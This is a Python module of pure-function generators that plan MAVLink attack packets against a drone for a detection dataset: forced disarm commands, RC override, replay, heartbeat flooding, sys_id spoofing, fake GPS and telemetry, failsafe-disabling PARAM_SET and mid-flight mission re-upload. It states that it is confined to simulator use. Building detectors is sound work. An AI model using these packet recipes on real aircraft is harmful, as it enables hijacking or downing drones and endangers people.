"""Attack generators: each turns a resolved phase + seeded RNG into a list of planned packets.

Every generator is a pure function (no sockets, no clock) so it can be unit-tested and replayed
byte-for-byte from a seed. The runner enforces the global rate/duration caps *before* calling these
(``resolve_phase``), sends the packets through the sensor's injection ports, and brackets each phase
with start/end labels. The component scenarios in ``docs/drone-anatomy.md`` (RC override,
motor test, companion, gimbal, geofence, telemetry IMU/alt/battery) are not separate code
paths: they are the right core ``attack_type`` with specific ``params``, so the label's
``attack_type`` stays correct.

This tooling exists to produce labelled traffic for the detector in local SITL only; the localhost
guard (``guard.py``) and the caps (``config.py``) are what keep it confined to the simulator.
"""

from __future__ import annotations

import random
from collections.abc import Callable, Iterator, Sequence
from dataclasses import dataclass
from typing import Any

from attacks.config import AttackConfig, Role
from attacks.frames import Encoder, Packet, schedule
from attacks.scenarios import PhaseSpec
from dronenet_common import AttackType

# Default injection side and packet rate per attack type (a scenario may override both).
DEFAULT_ROLE: dict[AttackType, Role] = {
    AttackType.COMMAND_INJECTION: Role.AS_GCS,
    AttackType.REPLAY: Role.AS_GCS,
    AttackType.FLOODING: Role.AS_GCS,
    AttackType.SPOOFED_SYSID: Role.AS_GCS,
    AttackType.GPS_TAMPERING: Role.AS_DRONE,
    AttackType.PARAM_TAMPERING: Role.AS_GCS,
    AttackType.MISSION_TAMPERING: Role.AS_GCS,
    AttackType.TELEMETRY_TAMPERING: Role.AS_DRONE,
}
DEFAULT_RATE_HZ: dict[AttackType, float] = {
    AttackType.COMMAND_INJECTION: 5.0,
    AttackType.REPLAY: 10.0,
    AttackType.FLOODING: 100.0,
    AttackType.SPOOFED_SYSID: 2.0,
    AttackType.GPS_TAMPERING: 5.0,
    AttackType.PARAM_TAMPERING: 2.0,
    AttackType.MISSION_TAMPERING: 0.5,
    AttackType.TELEMETRY_TAMPERING: 10.0,
}


@dataclass(frozen=True)
class EffectivePhase:
    """A phase after default resolution and cap clamping — what the generators actually run."""

    attack_type: AttackType
    duration_s: float
    target_sys_id: int
    attacker_sys_id: int
    attacker_port: int
    attacker_ip: str
    role: Role
    rate_hz: float
    params: dict[str, Any]

    def label_attacker(self) -> dict[str, Any]:
        return {"ip": self.attacker_ip, "port": self.attacker_port, "sys_id": self.attacker_sys_id}

    def label_params(self) -> dict[str, Any]:
        return {
            "role": self.role.value,
            "rate_hz": self.rate_hz,
            "duration_s": self.duration_s,
            **self.params,
        }


def resolve_phase(phase: PhaseSpec, cfg: AttackConfig, attacker_ip: str) -> EffectivePhase:
    """Apply default role/rate and clamp rate and duration to the hard caps (FR-12)."""
    role = phase.role or DEFAULT_ROLE[phase.attack_type]
    rate = phase.rate_hz or DEFAULT_RATE_HZ[phase.attack_type]
    return EffectivePhase(
        attack_type=phase.attack_type,
        duration_s=min(phase.duration_s, cfg.max_duration_s),
        target_sys_id=phase.target_sys_id,
        attacker_sys_id=phase.attacker.sys_id,
        attacker_port=phase.attacker.port,
        attacker_ip=attacker_ip,
        role=role,
        rate_hz=min(rate, cfg.max_rate_hz),
        params=dict(phase.params),
    )


def _pad(values: Sequence[float], n: int, fill: float = 0.0) -> list[float]:
    vals = list(values)[:n]
    return vals + [fill] * (n - len(vals))


def _command_injection(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    enc = Encoder(
        int(p.params.get("source_sys_id", p.attacker_sys_id)),
        int(p.params.get("source_comp_id", 1)),
    )
    message = p.params.get("message", "command_long")
    target = p.target_sys_id
    for off in schedule(p.rate_hz, p.duration_s, rng):
        if message == "rc_override":  # RC_CHANNELS_OVERRIDE (70)
            chans = _pad(p.params.get("channels", [1500] * 8), 8, 0)
            msg = enc.encoder.rc_channels_override_encode(target, 1, *(int(c) for c in chans))
            note = "RC_CHANNELS_OVERRIDE(70)"
        elif message == "gimbal":  # COMMAND_LONG DO_GIMBAL_MANAGER_PITCHYAW (1000)
            params = _pad(p.params.get("command_params", [0, 0]), 7)
            msg = enc.encoder.command_long_encode(target, 1, 1000, 0, *params)
            note = "COMMAND_LONG(76) DO_GIMBAL_MANAGER_PITCHYAW(1000)"
        elif message == "set_mode":  # SET_MODE (11)
            msg = enc.encoder.set_mode_encode(
                target, int(p.params.get("base_mode", 1)), int(p.params.get("custom_mode", 0))
            )
            note = "SET_MODE(11)"
        else:  # COMMAND_LONG (76); default MAV_CMD_COMPONENT_ARM_DISARM (400), force magic value
            command = int(p.params.get("command", 400))
            params = _pad(p.params.get("command_params", [0, 21196, 0, 0, 0, 0, 0]), 7)
            msg = enc.encoder.command_long_encode(target, 1, command, 0, *params)
            note = f"COMMAND_LONG(76) command={command}"
        yield Packet(off, p.role, enc.frame(msg), note)


def _replay(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # Capture a short valid-looking sequence once, then re-send the identical bytes. Re-sending the
    # same frames reproduces the replay signals: duplicate payload hashes and repeated/010 seq.
    enc = Encoder(
        int(p.params.get("captured_sys_id", 255)), int(p.params.get("captured_comp_id", 190))
    )
    count = int(p.params.get("count", 5))
    captured = [
        enc.frame(enc.encoder.command_long_encode(p.target_sys_id, 1, 176, 0, 1, 4, 0, 0, 0, 0, 0))
        for _ in range(count)
    ]
    speedup = float(p.params.get("speedup", 1.0))  # 1.0 = original timing, >1 = fast replay
    jitter = 0.0 if speedup == 1.0 else 0.1
    for i, off in enumerate(schedule(p.rate_hz * speedup, p.duration_s, rng, jitter=jitter)):
        yield Packet(
            off, p.role, captured[i % len(captured)], "replayed COMMAND_LONG (identical bytes)"
        )


def _flooding(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    enc = Encoder(int(p.params.get("source_sys_id", p.attacker_sys_id)), 1)
    message = p.params.get("message", "heartbeat")
    for off in schedule(p.rate_hz, p.duration_s, rng, jitter=0.02):
        if message == "param_request_list":  # PARAM_REQUEST_LIST (21)
            msg = enc.encoder.param_request_list_encode(p.target_sys_id, 1)
            note = "PARAM_REQUEST_LIST(21) flood"
        else:  # HEARTBEAT (0)
            msg = enc.encoder.heartbeat_encode(6, 8, 0, 0, 4)
            note = "HEARTBEAT(0) flood"
        yield Packet(off, p.role, enc.frame(msg), note)


def _spoofed_sysid(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # Pose as an identity that already exists on the link (default: the real GCS, sys_id 255)
    # but from a new endpoint - the "same sys_id, two endpoints" signal.
    spoof = int(p.params.get("spoof_sys_id", 255))
    enc = Encoder(spoof, int(p.params.get("source_comp_id", 190)))
    for off in schedule(p.rate_hz, p.duration_s, rng):
        msg = enc.encoder.heartbeat_encode(6, 8, 0, 0, 4)
        yield Packet(off, p.role, enc.frame(msg), f"HEARTBEAT(0) spoofing sys_id {spoof}")


def _gps_tampering(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # Injected GLOBAL_POSITION_INT (33) that appears to come from the drone, drifting faster
    # than any multirotor could fly (impossible implied speed).
    enc = Encoder(p.target_sys_id, 1)
    lat0, lon0 = int(p.params.get("lat", 473977000)), int(p.params.get("lon", 85456000))
    alt_mm = int(p.params.get("alt_mm", 20000))
    drift = float(
        p.params.get("drift_deg_per_s", 0.001)
    )  # 0.001 deg/s ~ 100 m/s: physically impossible
    for off in schedule(p.rate_hz, p.duration_s, rng):
        lat = lat0 + int(drift * 1e7 * off)
        msg = enc.encoder.global_position_int_encode(
            int(off * 1000), lat, lon0, alt_mm, alt_mm, 0, 0, 0, 0
        )
        yield Packet(off, p.role, enc.frame(msg), "GLOBAL_POSITION_INT(33) tampered")


def _param_tampering(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # PARAM_SET (23) on a safety-critical parameter from a non-GCS endpoint (e.g. disable a
    # failsafe or the geofence). MAV_PARAM_TYPE_INT32 = 6.
    enc = Encoder(int(p.params.get("source_sys_id", p.attacker_sys_id)), 1)
    param_id = str(p.params.get("param_id", "NAV_RCL_ACT"))
    value = float(p.params.get("value", 0.0))
    param_type = int(p.params.get("param_type", 6))
    for off in schedule(p.rate_hz, p.duration_s, rng):
        msg = enc.encoder.param_set_encode(
            p.target_sys_id, 1, param_id.encode()[:16], value, param_type
        )
        yield Packet(off, p.role, enc.frame(msg), f"PARAM_SET(23) {param_id}={value}")


def _mission_tampering(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # Mission re-upload mid-flight: MISSION_COUNT (44) then MISSION_ITEM_INT (73) items.
    enc = Encoder(int(p.params.get("source_sys_id", p.attacker_sys_id)), 1)
    count = int(p.params.get("count", 2))
    lat0, lon0 = int(p.params.get("lat", 473980000)), int(p.params.get("lon", 85460000))
    alt = float(p.params.get("alt", 30.0))
    for off in schedule(p.rate_hz, p.duration_s, rng):
        yield Packet(
            off,
            p.role,
            enc.frame(enc.encoder.mission_count_encode(p.target_sys_id, 1, count)),
            "MISSION_COUNT(44)",
        )
        for seq in range(count):
            item = enc.encoder.mission_item_int_encode(
                p.target_sys_id,
                1,
                seq,
                3,
                16,
                1 if seq == 0 else 0,
                1,
                0,
                0,
                0,
                0,
                lat0 + seq * 1000,
                lon0,
                alt,
            )
            yield Packet(off, p.role, enc.frame(item), f"MISSION_ITEM_INT(73) seq={seq}")


def _telemetry_tampering(p: EffectivePhase, rng: random.Random) -> Iterator[Packet]:
    # False telemetry that appears to come from the drone: IMU (ATTITUDE 30), altitude
    # (VFR_HUD 74) or battery (BATTERY_STATUS 147).
    enc = Encoder(p.target_sys_id, 1)
    subtype = p.params.get("subtype", "imu")
    for off in schedule(p.rate_hz, p.duration_s, rng):
        if subtype == "alt":
            msg = enc.encoder.vfr_hud_encode(
                5.0, 5.0, 90, 50, float(p.params.get("alt", 500.0)), 0.0
            )
            note = "VFR_HUD(74) fake altitude"
        elif subtype == "battery":
            voltages = _pad([int(p.params.get("millivolts", 3000))], 10, 0)
            msg = enc.encoder.battery_status_encode(
                0,
                0,
                0,
                2000,
                [int(v) for v in voltages],
                -1,
                -1,
                -1,
                int(p.params.get("remaining", 5)),
            )
            note = "BATTERY_STATUS(147) fake"
        else:
            msg = enc.encoder.attitude_encode(
                int(off * 1000), float(p.params.get("roll", 1.5)), 0.0, 0.0, 0.0, 0.0, 0.0
            )
            note = "ATTITUDE(30) fake"
        yield Packet(off, p.role, enc.frame(msg), note)


GENERATORS: dict[AttackType, Callable[[EffectivePhase, random.Random], Iterator[Packet]]] = {
    AttackType.COMMAND_INJECTION: _command_injection,
    AttackType.REPLAY: _replay,
    AttackType.FLOODING: _flooding,
    AttackType.SPOOFED_SYSID: _spoofed_sysid,
    AttackType.GPS_TAMPERING: _gps_tampering,
    AttackType.PARAM_TAMPERING: _param_tampering,
    AttackType.MISSION_TAMPERING: _mission_tampering,
    AttackType.TELEMETRY_TAMPERING: _telemetry_tampering,
}


def first_malicious_offset(
    attack_type: AttackType, frames: Sequence[tuple[float, bytes]]
) -> float | None:
    """Offset of the first frame that carries the attack's signal (ADR-0017), from (offset, bytes).

    A replay's first frames are fresh copies being "captured"; only a repeat of bytes already sent
    is a replay, so its signal starts at the first repeated frame. Every other attack's first frame
    is already malicious. None if the phase sends nothing (or a replay never repeats).
    """
    ordered = sorted(frames, key=lambda f: f[0])
    if attack_type is not AttackType.REPLAY:
        return ordered[0][0] if ordered else None
    seen: set[bytes] = set()
    for offset, data in ordered:
        if data in seen:
            return offset
        seen.add(data)
    return None


def generate(phase: EffectivePhase, rng: random.Random) -> list[Packet]:
    """All packets a resolved phase would send, in order (byte-identical for a given seed)."""
    return list(GENERATORS[phase.attack_type](phase, rng))
